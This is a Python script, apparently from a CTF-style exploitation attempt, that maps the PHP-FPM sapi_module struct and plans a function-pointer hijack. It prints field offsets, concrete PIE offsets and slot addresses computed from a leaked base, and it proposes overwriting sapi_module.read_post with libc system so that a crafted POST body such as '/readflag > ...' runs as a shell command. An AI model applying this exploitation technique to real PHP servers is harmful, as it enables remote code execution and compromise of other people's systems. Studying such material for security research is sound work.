#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path


ROOT = Path(__file__).resolve().parent
SRC = ROOT.parent / "attempt-codex-01" / "build" / "php-src"
OUT = ROOT / "sapi_readpost_target_analysis.out"


FIELDS = [
    ("name", 0x00),
    ("pretty_name", 0x08),
    ("startup", 0x10),
    ("shutdown", 0x18),
    ("activate", 0x20),
    ("deactivate", 0x28),
    ("ub_write", 0x30),
    ("flush", 0x38),
    ("get_stat", 0x40),
    ("getenv", 0x48),
    ("sapi_error", 0x50),
    ("header_handler", 0x58),
    ("send_headers", 0x60),
    ("send_header", 0x68),
    ("read_post", 0x70),
    ("read_cookies", 0x78),
    ("register_server_variables", 0x80),
    ("log_message", 0x88),
    ("get_request_time", 0x90),
    ("terminate_process", 0x98),
    ("php_ini_path_override", 0xA0),
    ("default_post_reader", 0xA8),
    ("treat_data", 0xB0),
]


def grep_lines(path: Path, needles: list[str]) -> list[str]:
    out = []
    for i, line in enumerate(path.read_text(errors="replace").splitlines(), 1):
        if any(n in line for n in needles):
            out.append(f"{path.relative_to(SRC)}:{i}:{line.strip()}")
    return out


def main() -> None:
    nm_text = (ROOT / "php_fpm_symbols.txt")
    if not nm_text.exists():
        # This file is a convenience cache for reviewers; the source of truth remains nm.
        pass
    lines = [
        "== candidate final target: sapi_module.read_post ==",
        "If an arbitrary write can persist across requests, overwrite sapi_module.read_post to libc system/one-gadget.",
        "On the next POST request, sapi_read_post_block() calls read_post(buffer, buflen).",
        "With read_post=system, arg0 is the raw POST buffer, so the command can start at byte 0 without the md5_file()/HTML prefixes that killed ub_write/log_message.",
        "A body like '/readflag > /home/work/scripts/.x; chmod 644 /home/work/scripts/.x #' should execute before PHP parsing recovers/crashes.",
        "Caveats: callback must persist in the same FPM worker; system() return value is treated as byte count; the POST buffer may not be NUL-terminated at count_bytes.",
        "",
        "== x86-64 sapi_module offsets ==",
    ]
    for name, off in FIELDS:
        marker = "  <== candidate" if name in {"read_post", "default_post_reader", "treat_data"} else ""
        lines.append(f"{off:#04x} {name}{marker}")

    lines += [
        "",
        "== static binary offsets from attempt 01 php-fpm ==",
        "sapi_module = PIE+0x181d0a0",
        "sapi_module.read_post = PIE+0x181d110",
        "sapi_module.default_post_reader = PIE+0x181d148",
        "sapi_module.treat_data = PIE+0x181d150",
        "With current leaked worker PIE base 0x57db45200000:",
        "  read_post slot = 0x57db46a1d110",
        "  default_post_reader slot = 0x57db46a1d148",
        "  treat_data slot = 0x57db46a1d150",
        "",
        "== source call-site evidence ==",
    ]
    for p, needles in [
        (SRC / "main" / "SAPI.c", ["sapi_module.read_post", "sapi_read_post_block", "default_post_reader"]),
        (SRC / "sapi" / "fpm" / "fpm" / "fpm_main.c", ["sapi_cgi_read_post"]),
        (SRC / "main" / "rfc1867.c", ["sapi_module.read_post"]),
    ]:
        lines.extend(grep_lines(p, needles))
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
